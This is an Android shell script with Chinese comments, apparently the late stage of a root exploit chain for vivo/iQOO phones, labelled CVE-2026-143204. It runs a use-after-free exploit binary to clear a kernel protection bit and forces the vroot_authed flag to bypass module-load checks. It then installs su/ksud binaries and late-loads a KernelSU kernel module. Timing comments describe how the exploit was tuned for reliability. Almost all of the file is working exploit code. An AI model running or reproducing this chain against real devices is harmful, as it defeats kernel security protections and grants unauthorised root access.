#!/system/bin/sh
# CVE-2026-143204 · vivo/iQOO 6.18 后段：解除 hooks_defend → KernelSU/SukiSU late-load
#
# 由 UMH root helper 以 root / SELinux permissive 执行：
#   1. libxwrite3 清 hooks_defend 的 vroot_authed q4 一次性保护位；
#   2. 写 /sys/kernel/bsp_security/vroot_authed=1，让模块加载检查走已授权分支；
#   3. 安装管理器提取出的 ksud + kernelsu.ko，kslate2 在私有 mount namespace 里
#      bind live kallsyms 后执行 ksud late-load（KMI android17-6.18）。
set -u

MARKER="${1:-}"
[ -n "$MARKER" ] || { echo "POST_NO_MARKER"; exit 2; }
DIR="${MARKER%/*}"
[ "$DIR" = "$MARKER" ] && DIR="."
PATH=/system/bin:/system/xbin:/vendor/bin:/sbin:/data/adb/ksu/bin
export PATH
cd /data/local/tmp 2>/dev/null || :

SLIDE="$(cat "$MARKER.slide" 2>/dev/null | tr -d ' \r\n')"
[ -n "$SLIDE" ] || { echo "POST_NO_SLIDE"; exit 1; }
case "$SLIDE" in
    0x*|0X*) SLIDE_ARG="$SLIDE" ;;
    *) SLIDE_ARG="0x$SLIDE" ;;
esac

XW="$DIR/xwrite3"
KSLATE2="$DIR/kslate2"
KSYMS="$DIR/ksyms_off.txt"
KSUD="$DIR/ksud"
KO="$DIR/kernelsu.ko"
for F in "$XW" "$KSLATE2" "$KSYMS" "$KSUD" "$KO"; do
    [ -r "$F" ] || { echo "POST_MISSING $F"; exit 1; }
done
chmod 755 "$XW" "$KSLATE2" "$KSUD" 2>/dev/null

DONE="$MARKER.xw3_done"
XWLOG="$DIR/xw3.log"
TRACE="$DIR/xw3_trace.log"
rm -f "$DONE" "$XWLOG" "$TRACE"

echo "POST_BEGIN slide=$SLIDE pkg=${KSU_PACKAGE:-}"
echo "MODULES_DISABLED=$(cat /proc/sys/kernel/modules_disabled 2>/dev/null | tr -d ' \r\n')"
echo "CMDLINE=$(cat /proc/cmdline 2>/dev/null | tr -d '\r\n')"
# iQOO 16 参考链在 root server 出现后只等 3 秒就启动 xwrite3；多等 20 秒
# 只会白耗时间（exploit 的 cleanup 在 helper 返回后才执行）。
echo "POST_SETTLE_WAIT 3"
sleep 3
# libxwrite3 的 enablers-only 模式完成后写 done 文件并持有 UAF fd 暂停；
# 不等待/不强杀这个进程。
LPE_TRACE_PATH="$TRACE" "$XW" --ksu-enablers-only "$SLIDE_ARG" "$DONE" \
    > "$XWLOG" 2>&1 < /dev/null &
echo "XW3_START pid=$!"
I=0
Q4=0
while [ "$I" -lt 75 ]; do
    # q4 清零后写 vroot_authed 才会成功；一旦成功就不必等 xwrite3
    # 后续可选的 kprobe 写步骤（参考链固定 25 秒后也直接写 vroot）。
    if echo 1 > /sys/kernel/bsp_security/vroot_authed 2>/dev/null; then
        VA="$(cat /sys/kernel/bsp_security/vroot_authed 2>/dev/null | tr -d ' \r\n')"
        if [ "$VA" = "1" ]; then
            Q4=1
            break
        fi
    fi
    if [ -f "$DONE" ]; then
        sleep 1
        if echo 1 > /sys/kernel/bsp_security/vroot_authed 2>/dev/null; then
            VA="$(cat /sys/kernel/bsp_security/vroot_authed 2>/dev/null | tr -d ' \r\n')"
            if [ "$VA" = "1" ]; then Q4=1; break; fi
        fi
        echo "XW3_DONE_BUT_Q4_NOT_UNLOCKED"
        break
    fi
    sleep 1
    I=$((I + 1))
done
if [ "$Q4" -ne 1 ]; then
    echo "XW3_TIMEOUT waited=$I"
    tail -30 "$XWLOG" 2>/dev/null
    exit 1
fi
echo "XW3_Q4_READY elapsed=$I"
# 10 秒总等待版本在 q4 用了 18 秒时直接继续，出现 VROOT_WRITE_RC=1；
# 说明按“从 xwrite3 启动算总时间”不对，必须在 q4 真正清零后再留稳定时间。
echo "XW3_POST_GRACE 4"
sleep 4
echo "XW3_Q4_GRACE_DONE elapsed=$((I + 4)) done=$([ -f "$DONE" ] && echo 1 || echo 0)"

# q4 清零后这里才会成功；直接失败就说明 hooks_defend/固件不匹配。
echo 1 > /sys/kernel/bsp_security/vroot_authed 2>/dev/null
RC=$?
VA="$(cat /sys/kernel/bsp_security/vroot_authed 2>/dev/null | tr -d ' \r\n')"
echo "VROOT_WRITE_RC=$RC VROOT_AUTHED=$VA"
[ "$VA" = "1" ] || { echo "VROOT_UNLOCK_FAILED"; exit 1; }

mkdir -p /data/adb/ksu/bin 2>/dev/null
cp -f "$KSUD" /data/adb/ksud || { echo "KSUD_INSTALL_FAIL"; exit 1; }
chmod 755 /data/adb/ksud
cp -f "$KO" /data/local/tmp/kernelsu.ko || { echo "KO_COPY_FAIL"; exit 1; }
chmod 644 /data/local/tmp/kernelsu.ko
ln -sf /data/adb/ksud /data/adb/ksu/bin/ksud 2>/dev/null
ln -sf /data/adb/ksud /data/adb/ksu/bin/su 2>/dev/null
if command -v restorecon >/dev/null 2>&1; then
    restorecon -R /data/adb/ksu /data/adb/ksud 2>/dev/null || :
fi
echo "KSU_FILES_INSTALLED ksud=$(wc -c < /data/adb/ksud 2>/dev/null) ko=$(wc -c < /data/local/tmp/kernelsu.ko 2>/dev/null)"

PKG="${KSU_PACKAGE:-me.weishu.kernelsu}"
"$KSLATE2" "$SLIDE_ARG" "$KSYMS" "$PKG"
KR="$?"
echo "KSLATE2_RC=$KR"
# KernelSU late-load 会立刻恢复 SELinux Enforcing；此后本 shell 在
# u:r:kernel:s0 下可能已不能执行 grep/sleep 或读 /proc/modules。
# 模块是否 Live 交给 UMH helper 的 probe（含 ksu_reboot_probe）判断；
# 这里只用 shell builtin 收尾，避免在 enforcing 下再调外部命令。
echo "POST_SCRIPT_DONE"
exit 0
